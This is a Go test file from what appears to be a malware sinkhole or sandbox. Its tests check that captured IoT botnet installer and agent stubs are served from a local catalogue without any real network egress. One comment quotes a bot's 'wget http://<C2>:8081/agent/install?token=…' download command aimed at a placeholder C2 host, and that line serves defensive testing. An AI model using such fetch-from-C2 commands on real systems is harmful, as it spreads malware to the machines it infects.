// SPDX-License-Identifier: LicenseRef-CMSD-1.0
// Copyright (c) 2026 CyberMind — Gérald Kerma <devel@cybermind.fr>
// Source-Disclosed License — All rights reserved except as expressly granted.
// See LICENCE-CMSD-1.0.md for terms.

package puits

import (
	"bufio"
	"net"
	"net/http"
	"net/netip"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"
)

// deposerCatalogue : place un artefact capturé dans passages/<id>/catalogue/<nom>, comme le fait le geste
// c2-iothunt-servir (le ctl copie depuis le catalogue du banc).
func deposerCatalogue(t *testing.T, b *banc, id, nom string, contenu []byte) {
	t.Helper()
	d := filepath.Join(b.p.dossier(id), "catalogue")
	if err := os.MkdirAll(d, 0o750); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(d, nom), contenu, 0o640); err != nil {
		t.Fatal(err)
	}
}

func contientSecret(s string) bool { return strings.Contains(s, "SECRET") }

// V1b path 1 (défaut) : /agent/install et /agent/agent.sh sont servis depuis le catalogue, AVEC la query string du
// robot (`?token=…`), sans aucun armement. L'agent s'installe, aucune sortie réelle.
func TestIothuntServirCatalogueDefaut(t *testing.T) {
	b := nouveauBanc(t, "p-serv")
	deposerCatalogue(t, b, "p-serv", "install", []byte("#!/bin/sh\n# installeur capturé\n"))
	deposerCatalogue(t, b, "p-serv", "agent.sh", []byte("#!/bin/sh\n# agent capturé\n"))

	code, c := requeteIothunt(t, b, "GET", "/agent/install?token=SECRET123&agent_id=deadbeef01", nil)
	if code != 200 || string(c) != "#!/bin/sh\n# installeur capturé\n" {
		t.Fatalf("install : %d %q", code, c)
	}
	code, c = requeteIothunt(t, b, "GET", "/agent/agent.sh?token=SECRET123", nil)
	if code != 200 || string(c) != "#!/bin/sh\n# agent capturé\n" {
		t.Fatalf("agent.sh : %d %q", code, c)
	}
	for _, x := range attendreLignes(t, b.p, "p-serv", 2) {
		if x.Verdict != "catalogue" || !strings.HasPrefix(x.Raison, RaisonHorsSession+";") {
			t.Fatalf("verdict/raison : %+v", x)
		}
	}
	if b.sorties.Load() != 0 {
		t.Fatal("sortie réseau pour un service de catalogue")
	}
}

// Catalogue vide : 404 (comportement #4661/#4574 inchangé) ; jamais d'invention, aucune sortie.
func TestIothuntServirCatalogueVide404(t *testing.T) {
	b := nouveauBanc(t, "p-vide")
	if code, _ := requeteIothunt(t, b, "GET", "/agent/install?token=X", nil); code != 404 {
		t.Fatalf("catalogue vide : %d (doit rester 404)", code)
	}
	if b.sorties.Load() != 0 {
		t.Fatal("sortie réseau")
	}
}

// V1b, aiguillage de l'acceptant : un « wget http://<C2>:8081/agent/install?token=… » redirigé sur l'acceptant TCP
// (port « autre ») est reconnu comme HTTP, routé vers le gestionnaire et servi depuis le catalogue. Avant, il tombait
// en flux C2 générique et rien n'était servi.
func TestIothuntServirAcceptantPortHaut(t *testing.T) {
	b := nouveauBancAvec(t, "p-8081", func(b *banc) {
		b.p.OrigDst = func(net.Conn) (netip.AddrPort, error) { return netip.MustParseAddrPort("8.8.4.4:8081"), nil }
	})
	deposerCatalogue(t, b, "p-8081", "install", []byte("CONNU-8081"))
	c, err := net.Dial("tcp4", b.p.Lies["autre-tcp"].String())
	if err != nil {
		t.Fatal(err)
	}
	defer c.Close()
	c.SetDeadline(time.Now().Add(5 * time.Second))
	c.Write([]byte("GET /agent/install?token=SECRET123 HTTP/1.1\r\nHost: 8.8.4.4:8081\r\nConnection: close\r\n\r\n"))
	r := bufio.NewReader(c)
	resp, err := http.ReadResponse(r, nil)
	if err != nil {
		t.Fatal(err)
	}
	defer resp.Body.Close()
	body := make([]byte, 64)
	n, _ := resp.Body.Read(body)
	if resp.StatusCode != 200 || string(body[:n]) != "CONNU-8081" {
		t.Fatalf("acceptant 8081 : %d %q", resp.StatusCode, body[:n])
	}
	l := attendreLignes(t, b.p, "p-8081", 1)[0]
	if l.Verdict != "catalogue" || l.Port != 8081 || b.sorties.Load() != 0 {
		t.Fatalf("ligne %+v sorties %d", l, b.sorties.Load())
	}
}
